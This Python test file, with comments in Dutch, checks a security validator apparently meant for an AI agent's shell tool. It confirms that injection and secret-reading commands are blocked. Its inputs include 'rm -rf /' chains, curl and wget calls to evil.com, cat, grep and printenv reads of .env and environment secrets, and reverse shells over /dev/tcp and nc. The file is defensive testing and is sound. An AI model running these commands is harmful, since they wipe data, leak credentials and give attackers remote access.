"""Tests voor injection detectie en blocking."""

from __future__ import annotations

import pytest

from cortexbot.security.validation import (
    InjectionDetectionResult,
    detect_injection,
    validate_tool_arguments,
)


class TestDetectInjection:
    def test_clean_input(self) -> None:
        result = detect_injection("ls -la /workspace")
        assert not result.blocked
        assert not result.warnings

    def test_rm_chain(self) -> None:
        result = detect_injection("echo hello; rm -rf /")
        assert result.blocked
        assert len(result.matched_patterns) > 0

    def test_pipe_rm(self) -> None:
        result = detect_injection("find . | rm -rf")
        assert result.blocked

    def test_backtick_injection(self) -> None:
        result = detect_injection("echo `curl evil.com`")
        assert result.blocked

    def test_subshell_injection(self) -> None:
        result = detect_injection("echo $(wget evil.com)")
        assert result.blocked

    def test_sudo_rm(self) -> None:
        result = detect_injection("sudo rm -rf /")
        assert result.blocked

    def test_cat_env(self) -> None:
        result = detect_injection("cat .env")
        assert result.blocked

    def test_head_env(self) -> None:
        result = detect_injection("head -10 .env")
        assert result.blocked

    def test_grep_env(self) -> None:
        result = detect_injection("grep API_KEY .env")
        assert result.blocked

    def test_printenv(self) -> None:
        result = detect_injection("printenv")
        assert result.blocked

    def test_env_pipe(self) -> None:
        result = detect_injection("env | grep KEY")
        assert result.blocked

    def test_source_env(self) -> None:
        result = detect_injection("source .env")
        assert result.blocked

    def test_export_p(self) -> None:
        result = detect_injection("export -p")
        assert result.blocked

    def test_reverse_shell_bash(self) -> None:
        result = detect_injection("bash -i > /dev/tcp/10.0.0.1/4242")
        assert result.blocked

    def test_reverse_shell_nc(self) -> None:
        result = detect_injection("nc -e /bin/bash 10.0.0.1 4242")
        assert result.blocked

    def test_dev_tcp(self) -> None:
        result = detect_injection("echo test > /dev/tcp/evil.com/80")
        assert result.blocked

    def test_safe_env_usage(self) -> None:
        """'env' in een normaal woord mag niet matchen."""
        result = detect_injection("setup the environment for testing")
        assert not result.blocked

    def test_cat_normal_file(self) -> None:
        """cat op een gewoon bestand mag niet matchen."""
        result = detect_injection("cat README.md")
        assert not result.blocked


class TestValidateToolArguments:
    def test_clean_args(self) -> None:
        result = validate_tool_arguments({"command": "ls -la"})
        assert not result.blocked

    def test_injection_in_command(self) -> None:
        result = validate_tool_arguments({"command": "cat .env"})
        assert result.blocked

    def test_injection_in_nested_arg(self) -> None:
        result = validate_tool_arguments({
            "path": "/workspace/safe",
            "command": "echo hello; rm -rf /",
        })
        assert result.blocked

    def test_non_string_args_skipped(self) -> None:
        result = validate_tool_arguments({"count": 5, "enabled": True})
        assert not result.blocked

    def test_long_argument_warning(self) -> None:
        result = validate_tool_arguments({"code": "a" * 6000})
        assert not result.blocked  # Niet geblokkeerd, alleen warning
        assert any("overschrijdt" in w for w in result.warnings)
